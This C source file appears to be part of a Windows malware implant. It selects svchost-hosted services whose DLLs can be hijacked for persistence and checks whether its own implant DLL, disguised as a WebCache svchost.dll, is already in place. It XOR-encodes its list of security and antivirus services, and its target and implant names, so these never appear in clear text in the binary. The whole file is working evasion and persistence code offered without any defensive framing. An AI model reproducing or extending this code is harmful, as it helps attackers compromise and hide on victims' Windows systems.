#include "fivenine_logic.h"

#include <string.h>

/*
 * Services that must never be hijacked: critical boot/system services,
 * security and antivirus components. XOR-encoded so the names never appear
 * in clear text in the binary; fivenine_is_blocked decodes them on the fly.
 */
typedef struct fivenine_block_entry_s {
    const unsigned char *encoded;
    size_t encoded_len;
} fivenine_block_entry_s;

static const unsigned char FVN_BLK_000[8] = {
    0x2D, 0x2F, 0x3B, 0x2F, 0x29, 0x3F, 0x28, 0x2C,
};
static const unsigned char FVN_BLK_001[4] = {
    0x18, 0x13, 0x0E, 0x09,
};
static const unsigned char FVN_BLK_002[6] = {
    0x0E, 0x32, 0x3F, 0x37, 0x3F, 0x29,
};
static const unsigned char FVN_BLK_003[8] = {
    0x1F, 0x2C, 0x3F, 0x34, 0x2E, 0x16, 0x35, 0x3D,
};
static const unsigned char FVN_BLK_004[8] = {
    0x09, 0x39, 0x32, 0x3F, 0x3E, 0x2F, 0x36, 0x3F,
};
static const unsigned char FVN_BLK_005[10] = {
    0x1E, 0x39, 0x35, 0x37, 0x16, 0x3B, 0x2F, 0x34,
    0x39, 0x32,
};
static const unsigned char FVN_BLK_006[5] = {
    0x08, 0x2A, 0x39, 0x09, 0x29,
};
static const unsigned char FVN_BLK_007[12] = {
    0x08, 0x2A, 0x39, 0x1F, 0x2A, 0x2E, 0x17, 0x3B,
    0x2A, 0x2A, 0x3F, 0x28,
};
static const unsigned char FVN_BLK_008[4] = {
    0x1E, 0x32, 0x39, 0x2A,
};
static const unsigned char FVN_BLK_009[8] = {
    0x1E, 0x34, 0x29, 0x39, 0x3B, 0x39, 0x32, 0x3F,
};
static const unsigned char FVN_BLK_010[12] = {
    0x16, 0x3B, 0x34, 0x37, 0x3B, 0x34, 0x09, 0x3F,
    0x28, 0x2C, 0x3F, 0x28,
};
static const unsigned char FVN_BLK_011[17] = {
    0x16, 0x3B, 0x34, 0x37, 0x3B, 0x34, 0x0D, 0x35,
    0x28, 0x31, 0x29, 0x2E, 0x3B, 0x2E, 0x33, 0x35,
    0x34,
};
static const unsigned char FVN_BLK_012[6] = {
    0x14, 0x3F, 0x2E, 0x37, 0x3B, 0x34,
};
static const unsigned char FVN_BLK_013[6] = {
    0x14, 0x36, 0x3B, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_014[9] = {
    0x0D, 0x33, 0x34, 0x1E, 0x3F, 0x3C, 0x3F, 0x34,
    0x3E,
};
static const unsigned char FVN_BLK_015[21] = {
    0x09, 0x3F, 0x39, 0x2F, 0x28, 0x33, 0x2E, 0x23,
    0x12, 0x3F, 0x3B, 0x36, 0x2E, 0x32, 0x09, 0x3F,
    0x28, 0x2C, 0x33, 0x39, 0x3F,
};
static const unsigned char FVN_BLK_016[6] = {
    0x37, 0x2A, 0x29, 0x29, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_017[7] = {
    0x0D, 0x36, 0x3B, 0x34, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_018[16] = {
    0x09, 0x32, 0x3F, 0x36, 0x36, 0x12, 0x0D, 0x1E,
    0x3F, 0x2E, 0x3F, 0x39, 0x2E, 0x33, 0x35, 0x34,
};
static const unsigned char FVN_BLK_019[20] = {
    0x1B, 0x2F, 0x3E, 0x33, 0x35, 0x1F, 0x34, 0x3E,
    0x2A, 0x35, 0x33, 0x34, 0x2E, 0x18, 0x2F, 0x33,
    0x36, 0x3E, 0x3F, 0x28,
};
static const unsigned char FVN_BLK_020[8] = {
    0x1B, 0x2F, 0x3E, 0x33, 0x35, 0x29, 0x28, 0x2C,
};
static const unsigned char FVN_BLK_021[8] = {
    0x19, 0x28, 0x23, 0x2A, 0x2E, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_022[13] = {
    0x1E, 0x3F, 0x2C, 0x33, 0x39, 0x3F, 0x13, 0x34,
    0x29, 0x2E, 0x3B, 0x36, 0x36,
};
static const unsigned char FVN_BLK_023[6] = {
    0x1E, 0x29, 0x37, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_024[5] = {
    0x3D, 0x2A, 0x29, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_025[8] = {
    0x33, 0x2A, 0x32, 0x36, 0x2A, 0x29, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_026[7] = {
    0x36, 0x37, 0x32, 0x35, 0x29, 0x2E, 0x29,
};
static const unsigned char FVN_BLK_027[8] = {
    0x34, 0x3F, 0x2E, 0x2A, 0x28, 0x35, 0x3C, 0x37,
};
static const unsigned char FVN_BLK_028[3] = {
    0x34, 0x29, 0x33,
};
static const unsigned char FVN_BLK_029[8] = {
    0x0A, 0x36, 0x2F, 0x3D, 0x0A, 0x36, 0x3B, 0x23,
};
static const unsigned char FVN_BLK_030[5] = {
    0x0A, 0x35, 0x2D, 0x3F, 0x28,
};
static const unsigned char FVN_BLK_031[7] = {
    0x0A, 0x28, 0x35, 0x3C, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_032[5] = {
    0x09, 0x3B, 0x37, 0x09, 0x29,
};
static const unsigned char FVN_BLK_033[4] = {
    0x09, 0x1F, 0x14, 0x09,
};
static const unsigned char FVN_BLK_034[7] = {
    0x09, 0x2A, 0x35, 0x35, 0x36, 0x3F, 0x28,
};
static const unsigned char FVN_BLK_035[7] = {
    0x09, 0x23, 0x29, 0x17, 0x3B, 0x33, 0x34,
};
static const unsigned char FVN_BLK_036[11] = {
    0x0F, 0x29, 0x3F, 0x28, 0x17, 0x3B, 0x34, 0x3B,
    0x3D, 0x3F, 0x28,
};
static const unsigned char FVN_BLK_037[7] = {
    0x0D, 0x69, 0x68, 0x0E, 0x33, 0x37, 0x3F,
};
static const unsigned char FVN_BLK_038[7] = {
    0x0D, 0x33, 0x34, 0x37, 0x3D, 0x37, 0x2E,
};
static const unsigned char FVN_BLK_039[10] = {
    0x0D, 0x2A, 0x34, 0x09, 0x3F, 0x28, 0x2C, 0x33,
    0x39, 0x3F,
};
static const unsigned char FVN_BLK_040[7] = {
    0x1B, 0x2A, 0x2A, 0x02, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_041[15] = {
    0x09, 0x2E, 0x3B, 0x2E, 0x3F, 0x08, 0x3F, 0x2A,
    0x35, 0x29, 0x33, 0x2E, 0x35, 0x28, 0x23,
};
static const unsigned char FVN_BLK_042[6] = {
    0x19, 0x1E, 0x0A, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_043[7] = {
    0x0D, 0x09, 0x3F, 0x3B, 0x28, 0x39, 0x32,
};
static const unsigned char FVN_BLK_044[6] = {
    0x0D, 0x3F, 0x39, 0x29, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_045[9] = {
    0x1C, 0x35, 0x34, 0x2E, 0x19, 0x3B, 0x39, 0x32,
    0x3F,
};
static const unsigned char FVN_BLK_046[11] = {
    0x0E, 0x3F, 0x28, 0x37, 0x09, 0x3F, 0x28, 0x2C,
    0x33, 0x39, 0x3F,
};
static const unsigned char FVN_BLK_047[20] = {
    0x18, 0x28, 0x35, 0x31, 0x3F, 0x28, 0x13, 0x34,
    0x3C, 0x28, 0x3B, 0x29, 0x2E, 0x28, 0x2F, 0x39,
    0x2E, 0x2F, 0x28, 0x3F,
};
static const unsigned char FVN_BLK_048[22] = {
    0x19, 0x35, 0x28, 0x3F, 0x17, 0x3F, 0x29, 0x29,
    0x3B, 0x3D, 0x33, 0x34, 0x3D, 0x08, 0x3F, 0x3D,
    0x33, 0x29, 0x2E, 0x28, 0x3B, 0x28,
};
static const unsigned char FVN_BLK_049[3] = {
    0x16, 0x09, 0x17,
};
static const unsigned char FVN_BLK_050[7] = {
    0x09, 0x2E, 0x35, 0x28, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_051[13] = {
    0x0E, 0x33, 0x37, 0x3F, 0x18, 0x28, 0x35, 0x31,
    0x3F, 0x28, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_052[11] = {
    0x0E, 0x35, 0x31, 0x3F, 0x34, 0x18, 0x28, 0x35,
    0x31, 0x3F, 0x28,
};
static const unsigned char FVN_BLK_053[14] = {
    0x0D, 0x3E, 0x33, 0x09, 0x3F, 0x28, 0x2C, 0x33,
    0x39, 0x3F, 0x12, 0x35, 0x29, 0x2E,
};
static const unsigned char FVN_BLK_054[13] = {
    0x0D, 0x3E, 0x33, 0x09, 0x23, 0x29, 0x2E, 0x3F,
    0x37, 0x12, 0x35, 0x29, 0x2E,
};
static const unsigned char FVN_BLK_055[19] = {
    0x0D, 0x33, 0x34, 0x12, 0x2E, 0x2E, 0x2A, 0x1B,
    0x2F, 0x2E, 0x35, 0x0A, 0x28, 0x35, 0x22, 0x23,
    0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_056[7] = {
    0x0D, 0x2F, 0x3E, 0x3C, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_057[10] = {
    0x17, 0x3B, 0x2A, 0x29, 0x18, 0x28, 0x35, 0x31,
    0x3F, 0x28,
};
static const unsigned char FVN_BLK_058[6] = {
    0x0F, 0x29, 0x35, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_059[7] = {
    0x32, 0x33, 0x3E, 0x29, 0x3F, 0x28, 0x2C,
};
static const unsigned char FVN_BLK_060[7] = {
    0x38, 0x2E, 0x32, 0x29, 0x3F, 0x28, 0x2C,
};
static const unsigned char FVN_BLK_061[3] = {
    0x18, 0x1C, 0x1F,
};
static const unsigned char FVN_BLK_062[6] = {
    0x11, 0x3F, 0x23, 0x13, 0x29, 0x35,
};
static const unsigned char FVN_BLK_063[7] = {
    0x17, 0x09, 0x33, 0x09, 0x19, 0x09, 0x13,
};
static const unsigned char FVN_BLK_064[3] = {
    0x0C, 0x09, 0x09,
};
static const unsigned char FVN_BLK_065[10] = {
    0x09, 0x3F, 0x29, 0x29, 0x33, 0x35, 0x34, 0x1F,
    0x34, 0x2C,
};
static const unsigned char FVN_BLK_066[8] = {
    0x29, 0x3F, 0x39, 0x36, 0x35, 0x3D, 0x35, 0x34,
};
static const unsigned char FVN_BLK_067[7] = {
    0x0E, 0x3B, 0x2A, 0x33, 0x09, 0x28, 0x2C,
};
static const unsigned char FVN_BLK_068[7] = {
    0x1B, 0x2A, 0x2A, 0x33, 0x34, 0x3C, 0x35,
};
static const unsigned char FVN_BLK_069[10] = {
    0x19, 0x29, 0x39, 0x09, 0x3F, 0x28, 0x2C, 0x33,
    0x39, 0x3F,
};
static const unsigned char FVN_BLK_070[8] = {
    0x14, 0x3F, 0x2E, 0x36, 0x35, 0x3D, 0x35, 0x34,
};
static const unsigned char FVN_BLK_071[8] = {
    0x2D, 0x37, 0x33, 0x1B, 0x2A, 0x09, 0x28, 0x2C,
};
static const unsigned char FVN_BLK_072[6] = {
    0x08, 0x3B, 0x29, 0x17, 0x3B, 0x34,
};
static const unsigned char FVN_BLK_073[8] = {
    0x0D, 0x38, 0x33, 0x35, 0x09, 0x28, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_074[6] = {
    0x0E, 0x28, 0x31, 0x0D, 0x31, 0x29,
};
static const unsigned char FVN_BLK_075[7] = {
    0x1E, 0x2F, 0x29, 0x37, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_076[11] = {
    0x1F, 0x2C, 0x3F, 0x34, 0x2E, 0x09, 0x23, 0x29,
    0x2E, 0x3F, 0x37,
};
static const unsigned char FVN_BLK_077[10] = {
    0x15, 0x34, 0x3F, 0x09, 0x23, 0x34, 0x39, 0x09,
    0x2C, 0x39,
};
static const unsigned char FVN_BLK_078[14] = {
    0x0D, 0x2A, 0x34, 0x0F, 0x29, 0x3F, 0x28, 0x09,
    0x3F, 0x28, 0x2C, 0x33, 0x39, 0x3F,
};
static const unsigned char FVN_BLK_079[12] = {
    0x0F, 0x37, 0x08, 0x3E, 0x2A, 0x09, 0x3F, 0x28,
    0x2C, 0x33, 0x39, 0x3F,
};
static const unsigned char FVN_BLK_080[7] = {
    0x09, 0x29, 0x2E, 0x2A, 0x09, 0x2C, 0x39,
};
static const unsigned char FVN_BLK_081[5] = {
    0x0B, 0x0D, 0x1B, 0x0C, 0x1F,
};

static const fivenine_block_entry_s FIVENINE_BLOCKLIST[] = {
    { FVN_BLK_000, sizeof(FVN_BLK_000) },
    { FVN_BLK_001, sizeof(FVN_BLK_001) },
    { FVN_BLK_002, sizeof(FVN_BLK_002) },
    { FVN_BLK_003, sizeof(FVN_BLK_003) },
    { FVN_BLK_004, sizeof(FVN_BLK_004) },
    { FVN_BLK_005, sizeof(FVN_BLK_005) },
    { FVN_BLK_006, sizeof(FVN_BLK_006) },
    { FVN_BLK_007, sizeof(FVN_BLK_007) },
    { FVN_BLK_008, sizeof(FVN_BLK_008) },
    { FVN_BLK_009, sizeof(FVN_BLK_009) },
    { FVN_BLK_010, sizeof(FVN_BLK_010) },
    { FVN_BLK_011, sizeof(FVN_BLK_011) },
    { FVN_BLK_012, sizeof(FVN_BLK_012) },
    { FVN_BLK_013, sizeof(FVN_BLK_013) },
    { FVN_BLK_014, sizeof(FVN_BLK_014) },
    { FVN_BLK_015, sizeof(FVN_BLK_015) },
    { FVN_BLK_016, sizeof(FVN_BLK_016) },
    { FVN_BLK_017, sizeof(FVN_BLK_017) },
    { FVN_BLK_018, sizeof(FVN_BLK_018) },
    { FVN_BLK_019, sizeof(FVN_BLK_019) },
    { FVN_BLK_020, sizeof(FVN_BLK_020) },
    { FVN_BLK_021, sizeof(FVN_BLK_021) },
    { FVN_BLK_022, sizeof(FVN_BLK_022) },
    { FVN_BLK_023, sizeof(FVN_BLK_023) },
    { FVN_BLK_024, sizeof(FVN_BLK_024) },
    { FVN_BLK_025, sizeof(FVN_BLK_025) },
    { FVN_BLK_026, sizeof(FVN_BLK_026) },
    { FVN_BLK_027, sizeof(FVN_BLK_027) },
    { FVN_BLK_028, sizeof(FVN_BLK_028) },
    { FVN_BLK_029, sizeof(FVN_BLK_029) },
    { FVN_BLK_030, sizeof(FVN_BLK_030) },
    { FVN_BLK_031, sizeof(FVN_BLK_031) },
    { FVN_BLK_032, sizeof(FVN_BLK_032) },
    { FVN_BLK_033, sizeof(FVN_BLK_033) },
    { FVN_BLK_034, sizeof(FVN_BLK_034) },
    { FVN_BLK_035, sizeof(FVN_BLK_035) },
    { FVN_BLK_036, sizeof(FVN_BLK_036) },
    { FVN_BLK_037, sizeof(FVN_BLK_037) },
    { FVN_BLK_038, sizeof(FVN_BLK_038) },
    { FVN_BLK_039, sizeof(FVN_BLK_039) },
    { FVN_BLK_040, sizeof(FVN_BLK_040) },
    { FVN_BLK_041, sizeof(FVN_BLK_041) },
    { FVN_BLK_042, sizeof(FVN_BLK_042) },
    { FVN_BLK_043, sizeof(FVN_BLK_043) },
    { FVN_BLK_044, sizeof(FVN_BLK_044) },
    { FVN_BLK_045, sizeof(FVN_BLK_045) },
    { FVN_BLK_046, sizeof(FVN_BLK_046) },
    { FVN_BLK_047, sizeof(FVN_BLK_047) },
    { FVN_BLK_048, sizeof(FVN_BLK_048) },
    { FVN_BLK_049, sizeof(FVN_BLK_049) },
    { FVN_BLK_050, sizeof(FVN_BLK_050) },
    { FVN_BLK_051, sizeof(FVN_BLK_051) },
    { FVN_BLK_052, sizeof(FVN_BLK_052) },
    { FVN_BLK_053, sizeof(FVN_BLK_053) },
    { FVN_BLK_054, sizeof(FVN_BLK_054) },
    { FVN_BLK_055, sizeof(FVN_BLK_055) },
    { FVN_BLK_056, sizeof(FVN_BLK_056) },
    { FVN_BLK_057, sizeof(FVN_BLK_057) },
    { FVN_BLK_058, sizeof(FVN_BLK_058) },
    { FVN_BLK_059, sizeof(FVN_BLK_059) },
    { FVN_BLK_060, sizeof(FVN_BLK_060) },
    { FVN_BLK_061, sizeof(FVN_BLK_061) },
    { FVN_BLK_062, sizeof(FVN_BLK_062) },
    { FVN_BLK_063, sizeof(FVN_BLK_063) },
    { FVN_BLK_064, sizeof(FVN_BLK_064) },
    { FVN_BLK_065, sizeof(FVN_BLK_065) },
    { FVN_BLK_066, sizeof(FVN_BLK_066) },
    { FVN_BLK_067, sizeof(FVN_BLK_067) },
    { FVN_BLK_068, sizeof(FVN_BLK_068) },
    { FVN_BLK_069, sizeof(FVN_BLK_069) },
    { FVN_BLK_070, sizeof(FVN_BLK_070) },
    { FVN_BLK_071, sizeof(FVN_BLK_071) },
    { FVN_BLK_072, sizeof(FVN_BLK_072) },
    { FVN_BLK_073, sizeof(FVN_BLK_073) },
    { FVN_BLK_074, sizeof(FVN_BLK_074) },
    { FVN_BLK_075, sizeof(FVN_BLK_075) },
    { FVN_BLK_076, sizeof(FVN_BLK_076) },
    { FVN_BLK_077, sizeof(FVN_BLK_077) },
    { FVN_BLK_078, sizeof(FVN_BLK_078) },
    { FVN_BLK_079, sizeof(FVN_BLK_079) },
    { FVN_BLK_080, sizeof(FVN_BLK_080) },
    { FVN_BLK_081, sizeof(FVN_BLK_081) },
    { NULL, 0U },
};


/*
 * Obfuscated service strings (XOR 0x5A). Decoded at runtime so the hijack
 * target and technique names never appear in clear text in the binary.
 */
enum { FVN_STR_KEY = 0x5A };

static const unsigned char FVN_E_SVCHOST_EXE[11] = {0x29, 0x2C, 0x39, 0x32, 0x35, 0x29,
                                                    0x2E, 0x74, 0x3F, 0x22, 0x3F};
static const unsigned char FVN_E_WEBCACHE_DLL[21] = {0x06, 0x0D, 0x3F, 0x38, 0x19, 0x3B, 0x39,
                                                     0x32, 0x3F, 0x06, 0x29, 0x2C, 0x39, 0x32,
                                                     0x35, 0x29, 0x2E, 0x74, 0x3E, 0x36, 0x36};

static void fvn_decode(char *out, const unsigned char *encoded, size_t len) {
    for (size_t i = 0U; i < len; i++) {
        out[i] = (char)(encoded[i] ^ FVN_STR_KEY);
    }
    out[len] = '\0';
}

static char fivenine_lower(char c) {
    if (c >= 'A' && c <= 'Z') {
        return (char)(c + ('a' - 'A'));
    }
    return c;
}

static bool fivenine_ci_starts_with(const char *text, const char *prefix, size_t prefix_len) {
    for (size_t i = 0U; i < prefix_len; i++) {
        if (text[i] == '\0') {
            return false;
        }
        if (fivenine_lower(text[i]) != fivenine_lower(prefix[i])) {
            return false;
        }
    }
    return true;
}

bool fivenine_ci_equals(const char *a, const char *b) {
    if (a == NULL || b == NULL) {
        return false;
    }
    while (*a != '\0' && *b != '\0') {
        if (fivenine_lower(*a) != fivenine_lower(*b)) {
            return false;
        }
        a++;
        b++;
    }
    return *a == *b;
}

bool fivenine_ci_contains(const char *haystack, const char *needle) {
    if (haystack == NULL || needle == NULL || needle[0] == '\0') {
        return false;
    }
    const size_t needle_len = strlen(needle);
    for (const char *cursor = haystack; *cursor != '\0'; cursor++) {
        if (fivenine_ci_starts_with(cursor, needle, needle_len)) {
            return true;
        }
    }
    return false;
}

bool fivenine_is_blocked(const char *name) {
    if (name == NULL) {
        return true;
    }
    for (size_t i = 0U; FIVENINE_BLOCKLIST[i].encoded != NULL; i++) {
        char decoded[32] = {0};
        fvn_decode(decoded, FIVENINE_BLOCKLIST[i].encoded, FIVENINE_BLOCKLIST[i].encoded_len);
        if (fivenine_ci_equals(name, decoded)) {
            return true;
        }
    }
    return false;
}

bool fivenine_dll_is_implant(const char *dll, const char *implant_dll) {
    if (dll == NULL || dll[0] == '\0') {
        return false;
    }
    if (implant_dll != NULL && implant_dll[0] != '\0' && fivenine_ci_equals(dll, implant_dll)) {
        return true;
    }

    char webcache_dll[32] = {0};
    fvn_decode(webcache_dll, FVN_E_WEBCACHE_DLL, sizeof(FVN_E_WEBCACHE_DLL));
    return fivenine_ci_contains(dll, webcache_dll);
}

bool fivenine_candidate_eligible(const fivenine_candidate_info_s *info, bool require_auto,
                                 const char *implant_dll) {
    if (info == NULL) {
        return false;
    }
    if (info->is_disabled) {
        return false;
    }
    if (require_auto && !info->is_auto_start) {
        return false;
    }
    char svchost_exe[16] = {0};
    fvn_decode(svchost_exe, FVN_E_SVCHOST_EXE, sizeof(FVN_E_SVCHOST_EXE));
    if (info->binary_path == NULL || strstr(info->binary_path, svchost_exe) == NULL) {
        return false;
    }
    if (!info->has_dll) {
        return false;
    }
    if (fivenine_dll_is_implant(info->dll, implant_dll)) {
        return false;
    }
    return true;
}
